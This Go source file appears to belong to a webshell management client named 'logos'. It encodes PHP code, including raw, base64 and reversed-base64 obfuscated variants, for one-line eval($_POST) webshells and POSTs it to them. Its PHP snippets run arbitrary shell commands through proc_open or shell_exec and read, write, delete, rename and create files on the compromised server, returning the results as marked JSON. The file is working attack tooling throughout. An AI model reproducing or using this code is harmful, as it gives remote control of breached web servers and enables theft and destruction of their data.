package payload

import (
	"context"
	"encoding/base64"
	"encoding/json"
	"errors"
	"fmt"
	"net/url"
	"strings"

	"logos/internal/model"
)

// miniResponse mirrors the JSON emitted by the one-line shell snippets.
type miniResponse struct {
	OK      *bool       `json:"ok"`
	Error   string      `json:"error"`
	Out     string      `json:"out"`
	Err     string      `json:"err"`
	Code    int         `json:"code"`
	Content string      `json:"content"`
	Base64  bool        `json:"base64"`
	Size    int64       `json:"size"`
	Entries []miniEntry `json:"entries"`
	Written int64       `json:"written"`
}

type miniEntry struct {
	Name    string `json:"name"`
	Path    string `json:"path"`
	Type    string `json:"type"`
	Size    int64  `json:"size"`
	Perm    string `json:"perm"`
	ModTime string `json:"modTime"`
}

// encodeMiniValue turns PHP code into the wire value for the selected mini
// shell encoding. The generated shells decode it as:
//
//	mini_raw    -> eval($_POST[param])
//	mini_base64 -> eval(base64_decode($_POST[param]))
//	mini_obf    -> eval(base64_decode(strrev($_POST[param])))
func encodeMiniValue(payload, code string) (string, error) {
	switch payload {
	case "mini_raw":
		return code, nil
	case "mini_base64":
		return base64.StdEncoding.EncodeToString([]byte(code)), nil
	case "mini_obf":
		return reverseString(base64.StdEncoding.EncodeToString([]byte(code))), nil
	default:
		return "", fmt.Errorf("不支持的 mini 编码方式 %q", payload)
	}
}

func reverseString(s string) string {
	b := []byte(s)
	for i, j := 0, len(b)-1; i < j; i, j = i+1, j-1 {
		b[i], b[j] = b[j], b[i]
	}
	return string(b)
}

// miniOutput is appended to every mini snippet: it prints the JSON result
// base64-encoded between the LOGOS_JSON markers.
const miniOutput = `
echo "\nLOGOS_JSON_BEGIN".base64_encode(json_encode($r, JSON_UNESCAPED_UNICODE | JSON_INVALID_UTF8_SUBSTITUTE))."LOGOS_JSON_END\n";`

const miniTestCode = `$r=array('ok'=>true,'out'=>PHP_VERSION.' · '.php_uname('s').' '.php_uname('r'),'err'=>'','code'=>0);`

const miniExecCode = `$cmd=base64_decode('__ARG0__');
$r=array('ok'=>true,'out'=>'','err'=>'','code'=>-1);
$done=false;
if(function_exists('proc_open')){
$spec=array(0=>array('pipe','r'),1=>array('pipe','w'),2=>array('pipe','w'));
$p=@proc_open($cmd,$spec,$pipes);
if(is_resource($p)){
if(isset($pipes[0])&&is_resource($pipes[0])){fclose($pipes[0]);}
$out=stream_get_contents($pipes[1]);fclose($pipes[1]);
$err=stream_get_contents($pipes[2]);fclose($pipes[2]);
$code=proc_close($p);
$r['out']=(string)$out;$r['err']=(string)$err;$r['code']=(int)$code;
$done=true;
}
}
if(!$done){
$out=@shell_exec($cmd.' 2>&1');
$r['out']=(string)$out;$r['err']='';$r['code']=-1;
}`

const miniListCode = `$p=base64_decode('__ARG0__');
if($p===''){$p='.';}
if(!is_dir($p)){$r=array('ok'=>false,'error'=>'目录不存在: '.$p);}
else{
$items=@scandir($p);
if($items===false){$r=array('ok'=>false,'error'=>'无法读取目录: '.$p);}
else{
$r=array('ok'=>true,'entries'=>array());
foreach($items as $name){
if($name==='.'||$name==='..'){continue;}
$full=rtrim($p,'/\\').DIRECTORY_SEPARATOR.$name;
$isDir=is_dir($full);
$e=array('name'=>$name,'path'=>$full,'type'=>$isDir?'dir':'file','size'=>0,'perm'=>'','modTime'=>'');
if(!$isDir){$sz=@filesize($full);$e['size']=$sz===false?0:$sz;}
$pm=@fileperms($full);$e['perm']=$pm===false?'':substr(sprintf('%o',$pm),-4);
$mt=@filemtime($full);$e['modTime']=$mt===false?'':date('Y-m-d H:i',$mt);
$r['entries'][]=$e;
}
}
}`

const miniReadCode = `$p=base64_decode('__ARG0__');
if(!file_exists($p)&&!is_link($p)){$r=array('ok'=>false,'error'=>'文件不存在: '.$p);}
elseif(is_dir($p)){$r=array('ok'=>false,'error'=>'目标是目录: '.$p);}
else{
$d=@file_get_contents($p);
if($d===false){$r=array('ok'=>false,'error'=>'读取失败: '.$p);}
else{$r=array('ok'=>true,'content'=>base64_encode($d),'base64'=>true,'size'=>strlen($d));}
}`

const miniWriteCode = `$p=base64_decode('__ARG0__');
$d=base64_decode('__ARG1__');
$dir=dirname($p);
if($dir!==''&&$dir!=='.'&&!is_dir($dir)){@mkdir($dir,0777,true);}
$n=@file_put_contents($p,$d);
if($n===false){$r=array('ok'=>false,'error'=>'写入失败: '.$p);}
else{$r=array('ok'=>true,'written'=>$n);}`

const miniDeleteCode = `$p=base64_decode('__ARG0__');
if(!file_exists($p)&&!is_link($p)){$r=array('ok'=>false,'error'=>'路径不存在: '.$p);}
else{
$rm=function($f) use (&$rm){
if(is_link($f)||is_file($f)){return @unlink($f);}
if(is_dir($f)){
$items=@scandir($f);
if($items!==false){foreach($items as $n){if($n==='.'||$n==='..'){continue;}if(!$rm($f.DIRECTORY_SEPARATOR.$n)){return false;}}}
return @rmdir($f);
}
return @unlink($f);
};
if(!$rm($p)){$r=array('ok'=>false,'error'=>'删除失败: '.$p);}
else{$r=array('ok'=>true);}
}`

const miniMkdirCode = `$p=base64_decode('__ARG0__');
if($p===''){$r=array('ok'=>false,'error'=>'目录路径为空');}
elseif(is_dir($p)){$r=array('ok'=>true);}
elseif(!@mkdir($p,0777,true)){$r=array('ok'=>false,'error'=>'创建目录失败: '.$p);}
else{$r=array('ok'=>true);}`

const miniRenameCode = `$o=base64_decode('__ARG0__');
$n=base64_decode('__ARG1__');
if($o===''||$n===''){$r=array('ok'=>false,'error'=>'路径为空');}
elseif(!file_exists($o)&&!is_link($o)){$r=array('ok'=>false,'error'=>'源路径不存在: '.$o);}
else{
$dir=dirname($n);
if($dir!==''&&$dir!=='.'&&!is_dir($dir)){@mkdir($dir,0777,true);}
if(!@rename($o,$n)){$r=array('ok'=>false,'error'=>'重命名失败: '.$o.' -> '.$n);}
else{$r=array('ok'=>true);}
}`

// fillSnippet replaces __ARGn__ placeholders without touching PHP format
// strings such as sprintf('%o', ...).
func fillSnippet(tmpl string, args ...string) string {
	for i, a := range args {
		tmpl = strings.ReplaceAll(tmpl, fmt.Sprintf("__ARG%d__", i), a)
	}
	return tmpl
}

func b64(s string) string {
	return base64.StdEncoding.EncodeToString([]byte(s))
}

// miniRequest encodes PHP code for the shell, POSTs it and decodes the
// LOGOS_JSON marker payload.
func (c *Client) miniRequest(ctx context.Context, code string) (*miniResponse, error) {
	value, err := encodeMiniValue(c.sess.Payload, code)
	if err != nil {
		return nil, err
	}
	form := url.Values{}
	form.Set(c.sess.Param, value)
	body, err := c.doPost(ctx, "application/x-www-form-urlencoded", []byte(form.Encode()))
	if err != nil {
		return nil, err
	}
	text := string(body)
	start := strings.Index(text, miniMarkerBegin)
	if start < 0 {
		return nil, fmt.Errorf("响应中缺少 %s 标记: %s", miniMarkerBegin, bodySnippet(body))
	}
	rest := text[start+len(miniMarkerBegin):]
	end := strings.Index(rest, miniMarkerEnd)
	if end < 0 {
		return nil, fmt.Errorf("响应中缺少 %s 标记: %s", miniMarkerEnd, bodySnippet(body))
	}
	payloadB64 := strings.TrimSpace(rest[:end])
	payloadJSON, err := base64.StdEncoding.DecodeString(payloadB64)
	if err != nil {
		return nil, fmt.Errorf("响应标记内容 base64 解码失败: %w（内容: %s）", err, bodySnippet([]byte(payloadB64)))
	}
	var resp miniResponse
	if err := json.Unmarshal(payloadJSON, &resp); err != nil {
		return nil, fmt.Errorf("响应 JSON 解析失败: %w（内容: %s）", err, bodySnippet(payloadJSON))
	}
	if resp.OK == nil {
		return nil, fmt.Errorf("响应缺少 ok 字段（内容: %s）", bodySnippet(payloadJSON))
	}
	if !*resp.OK {
		return nil, errors.New(nonEmpty(resp.Error, "目标返回失败（未提供错误信息）"))
	}
	return &resp, nil
}

func (c *Client) miniTest(ctx context.Context) (string, error) {
	resp, err := c.miniRequest(ctx, miniTestCode+miniOutput)
	if err != nil {
		return "", err
	}
	if out := strings.TrimSpace(resp.Out); out != "" {
		return "php " + out, nil
	}
	return "php mini ok", nil
}

func (c *Client) miniExec(ctx context.Context, command string) (model.ExecResult, error) {
	code := fillSnippet(miniExecCode, b64(command)) + miniOutput
	resp, err := c.miniRequest(ctx, code)
	if err != nil {
		return model.ExecResult{}, err
	}
	return model.ExecResult{
		Stdout:   resp.Out,
		Stderr:   resp.Err,
		ExitCode: resp.Code,
	}, nil
}

func (c *Client) miniList(ctx context.Context, dir string) ([]model.FileEntry, error) {
	code := fillSnippet(miniListCode, b64(dir)) + miniOutput
	resp, err := c.miniRequest(ctx, code)
	if err != nil {
		return nil, err
	}
	entries := make([]model.FileEntry, 0, len(resp.Entries))
	for _, e := range resp.Entries {
		entries = append(entries, model.FileEntry{
			Name:    e.Name,
			Path:    e.Path,
			Type:    e.Type,
			Size:    e.Size,
			Perm:    e.Perm,
			ModTime: e.ModTime,
		})
	}
	return entries, nil
}

func (c *Client) miniRead(ctx context.Context, p string) ([]byte, error) {
	code := fillSnippet(miniReadCode, b64(p)) + miniOutput
	resp, err := c.miniRequest(ctx, code)
	if err != nil {
		return nil, err
	}
	raw, err := decodeBase64Flexible(resp.Content)
	if err != nil {
		return nil, fmt.Errorf("读取 %s 的响应 base64 解码失败: %w", p, err)
	}
	return raw, nil
}

func (c *Client) miniWrite(ctx context.Context, p string, raw []byte) error {
	code := fillSnippet(miniWriteCode, b64(p), base64.StdEncoding.EncodeToString(raw)) + miniOutput
	_, err := c.miniRequest(ctx, code)
	return err
}

func (c *Client) miniDelete(ctx context.Context, p string) error {
	code := fillSnippet(miniDeleteCode, b64(p)) + miniOutput
	_, err := c.miniRequest(ctx, code)
	return err
}

func (c *Client) miniMkdir(ctx context.Context, p string) error {
	code := fillSnippet(miniMkdirCode, b64(p)) + miniOutput
	_, err := c.miniRequest(ctx, code)
	return err
}

func (c *Client) miniRename(ctx context.Context, oldPath, newPath string) error {
	code := fillSnippet(miniRenameCode, b64(oldPath), b64(newPath)) + miniOutput
	_, err := c.miniRequest(ctx, code)
	return err
}
